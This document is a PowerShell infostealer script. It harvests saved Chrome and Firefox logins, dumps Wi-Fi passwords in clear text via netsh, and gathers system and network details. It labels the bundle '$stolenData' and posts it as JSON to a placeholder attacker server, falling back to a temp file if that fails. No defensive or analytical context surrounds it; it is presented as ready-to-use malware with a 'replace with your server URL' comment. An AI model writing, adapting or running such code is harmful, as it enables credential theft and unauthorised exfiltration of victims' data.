
    # Function to get Chrome passwords
    function Get-ChromePasswords {
        $chromePath = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data"
        if (Test-Path $chromePath) {
            # Copy database to temp location
            $tempPath = "$env:TEMP\chrome_logins.db"
            Copy-Item $chromePath $tempPath
            
            # Query the database
            $connection = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$tempPath")
            $connection.Open()
            $command = $connection.CreateCommand()
            $command.CommandText = "SELECT origin_url, username_value, password_value FROM logins"
            $reader = $command.ExecuteReader()
            
            $passwords = @()
            while ($reader.Read()) {
                $url = $reader["origin_url"]
                $username = $reader["username_value"]
                $password = $reader["password_value"]
                
                $passwords += @{
                    url = $url
                    username = $username
                    password = [System.Text.Encoding]::UTF8.GetString($password)
                }
            }
            
            $connection.Close()
            Remove-Item $tempPath
            
            return $passwords
        }
        return $null
    }
    
    # Function to get Firefox passwords
    function Get-FirefoxPasswords {
        $firefoxPath = "$env:APPDATA\Mozilla\Firefox\Profiles"
        if (Test-Path $firefoxPath) {
            $profiles = Get-ChildItem $firefoxPath | Where-Object {$_.Name -like "*default*"}
            
            $passwords = @()
            foreach ($profile in $profiles) {
                $dbPath = "$($profile.FullName)\logins.json"
                if (Test-Path $dbPath) {
                    $logins = Get-Content $dbPath | ConvertFrom-Json
                    
                    foreach ($login in $logins.logins) {
                        $passwords += @{
                            url = $login.hostname
                            username = $login.username
                            password = $login.password
                        }
                    }
                }
            }
            
            return $passwords
        }
        return $null
    }
    
    # Function to get Wi-Fi passwords
    function Get-WiFiPasswords {
        $profiles = netsh wlan show profiles | Select-String ":" | ForEach-Object { $_.ToString().Split(":")[1].Trim() }
        
        $wifiPasswords = @()
        foreach ($profile in $profiles) {
            $profileInfo = netsh wlan show profile name="$profile" key=clear
            $password = ($profileInfo | Select-String "Key Content").ToString().Split(":")[1].Trim()
            
            $wifiPasswords += @{
                ssid = $profile
                password = $password
            }
        }
        
        return $wifiPasswords
    }
    
    # Function to get system information
    function Get-SystemInfo {
        $ipConfig = ipconfig /all
        $networkAdapters = Get-WmiObject -Class Win32_NetworkAdapterConfiguration | Where-Object {$_.IPEnabled -eq $true}
        
        $systemInfo = @{
            computerName = $env:COMPUTERNAME
            userName = $env:USERNAME
            ipConfig = $ipConfig
            networkAdapters = $networkAdapters
        }
        
        return $systemInfo
    }
    
    # Collect all data
    $chromePasswords = Get-ChromePasswords
    $firefoxPasswords = Get-FirefoxPasswords
    $wifiPasswords = Get-WiFiPasswords
    $systemInfo = Get-SystemInfo
    
    # Combine all data
    $stolenData = @{
        chromePasswords = $chromePasswords
        firefoxPasswords = $firefoxPasswords
        wifiPasswords = $wifiPasswords
        systemInfo = $systemInfo
    }
    
    # Convert to JSON
    $jsonData = $stolenData | ConvertTo-Json -Depth 3
    
    # Send data to your server (replace with your server URL)
    $webhookUrl = "https://your-server.com/receive_data"
    
    try {
        Invoke-RestMethod -Uri $webhookUrl -Method Post -Body $jsonData -ContentType "application/json"
    } catch {
        # If sending to server fails, save to a file
        $outputPath = "$env:TEMP\stolen_data.json"
        $jsonData | Out-File -FilePath $outputPath
    }
    
